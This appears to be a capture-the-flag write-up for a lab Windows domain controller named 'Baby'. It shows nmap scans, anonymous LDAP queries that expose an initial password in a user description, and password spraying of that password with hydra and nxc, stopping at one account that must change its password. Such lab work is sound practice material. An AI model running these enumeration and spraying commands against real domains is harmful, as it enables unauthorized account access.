# Baby

# nmap

```shell
target_IP=10.129.234.71;ports=$(nmap -p- --min-rate=1000 -T4 "$target_IP" | grep '^[0-9]' | cut -d '/' -f 1 | tr '\n' ',' | sed s/,$//); echo $ports
53,88,135,389,445,464,593,636,3268,3269,3389,5985,9389,49664,49669,53741,53753,54720,61730,61731

nmap -p$ports -sV -sC $target_IP
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-22 10:51 +0100
Nmap scan report for 10.129.234.71
Host is up (0.024s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-22 09:51:23Z)
135/tcp   open  msrpc         Microsoft Windows RPC
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: baby.vl, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: baby.vl, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=BabyDC.baby.vl
| Not valid before: 2026-12-21T09:18:25
|_Not valid after:  2027-06-22T09:18:25
| rdp-ntlm-info: 
|   Target_Name: BABY
|   NetBIOS_Domain_Name: BABY
|   NetBIOS_Computer_Name: BABYDC
|   DNS_Domain_Name: baby.vl
|   DNS_Computer_Name: BabyDC.baby.vl
|   DNS_Tree_Name: baby.vl
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-22T09:52:11+00:00
|_ssl-date: 2026-12-22T09:52:31+00:00; 0s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
53741/tcp open  msrpc         Microsoft Windows RPC
53753/tcp open  msrpc         Microsoft Windows RPC
54720/tcp open  msrpc         Microsoft Windows RPC
61730/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
61731/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: BABYDC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-22T09:52:12
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 76.01 seconds
```

## ldap

```shell
ldapsearch -x -H ldap://10.129.234.71 -s base -b "" namingContexts defaultNamingContext
ldapsearch -x -H ldap://10.129.234.71 -b "DC=baby,DC=vl"
ldapsearch -x -H ldap://10.129.234.71 -b "DC=baby,DC=vl" '(&(objectClass=user)(!(objectClass=computer)))' sAMAccountName displayName description
```

```
# Teresa Bell, it, baby.vl
dn: CN=Teresa Bell,OU=it,DC=baby,DC=vl
description: Set initial password to BabyStart123!
displayName: Teresa Bell
sAMAccountName: Teresa.Bell
```
```
Teresa.Bell
BabyStart123!
```
### Listing user

```shell
┌──(kali㉿kali)-[~/htb/machine/baby]
└─$ ldapsearch -x -H ldap://10.129.234.71 -b "DC=baby,DC=vl" '(&(objectClass=user)(!(objectClass=computer)))' sAMAccountName | grep sAMAccountName: | cut -d ':' -f 2 > user.txt

┌──(kali㉿kali)-[~/htb/machine/baby]
└─$ cat user.txt  
 Guest
 Jacqueline.Barnett
 Ashley.Webb
 Hugh.George
 Leonard.Dyer
 Connor.Wilkinson
 Joseph.Hughes
 Kerry.Wilson
 Teresa.Bell
```

#### hydra
```shell
hydra -L user.txt -p 'BabyStart123!' ldap3://10.129.234.71 -t 1 -V 
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-22 14:42:41
[DATA] max 1 task per 1 server, overall 1 task, 9 login tries (l:9/p:1), ~9 tries per task
[DATA] attacking ldap3://10.129.234.71:389/
[ATTEMPT] target 10.129.234.71 - login "Guest" - pass "BabyStart123!" - 1 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Jacqueline.Barnett" - pass "BabyStart123!" - 2 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Ashley.Webb" - pass "BabyStart123!" - 3 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Hugh.George" - pass "BabyStart123!" - 4 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Leonard.Dyer" - pass "BabyStart123!" - 5 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Connor.Wilkinson" - pass "BabyStart123!" - 6 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Joseph.Hughes" - pass "BabyStart123!" - 7 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Kerry.Wilson" - pass "BabyStart123!" - 8 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Teresa.Bell" - pass "BabyStart123!" - 9 of 9 [child 0] (0/0)
1 of 1 target completed, 0 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-22 14:42:42

```

#### nxc
```shell
nxc ldap baby.vl -u user.txt -p 'BabyStart123!' --continue-on-success
LDAP        10.129.234.71   389    BABYDC           [*] Windows Server 2022 Build 20348 (name:BABYDC) (domain:baby.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Guest:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Jacqueline.Barnett:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Ashley.Webb:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Hugh.George:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Leonard.Dyer:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Connor.Wilkinson:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Joseph.Hughes:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Kerry.Wilson:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Teresa.Bell:BabyStart123!
```

#### extar user

```shell
ldapsearch -x -b "dc=baby, dc=vl" "*" -H ldap://BabyDC.baby.vl "(&(objectCategory=person)(objectClass=user)(description=*))" sAMAccountName description | grep dn | cut -d ':' -f2 | sed 's/^ //g' | cut -d ',' -f1 | sed 's/CN=//g' | grep -v -f user.txt > user2.txt

Administrator
krbtgt
Domain Computers
Domain Controllers
Schema Admins
Enterprise Admins
Cert Publishers
Domain Admins
Domain Users
Group Policy Creator Owners
RAS and IAS Servers
Allowed RODC Password Replication Group
Denied RODC Password Replication Group
Read-only Domain Controllers
Enterprise Read-only Domain Controllers
Cloneable Domain Controllers
Protected Users
Key Admins
Enterprise Key Admins
DnsAdmins
DnsUpdateProxy
dev
Ian Walker
it
Caroline Robinson
```
On épure
```shell
cat user2.txt      
Administrator
Ian.Walker
Caroline.Robinson
```
#### nxc
bingo
```shell
nxc ldap baby.vl -u user2.txt -p 'BabyStart123!' --continue-on-success
LDAP        10.129.234.71   389    BABYDC           [*] Windows Server 2022 Build 20348 (name:BABYDC) (domain:baby.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Administrator:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Ian.Walker:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Caroline.Robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE
```
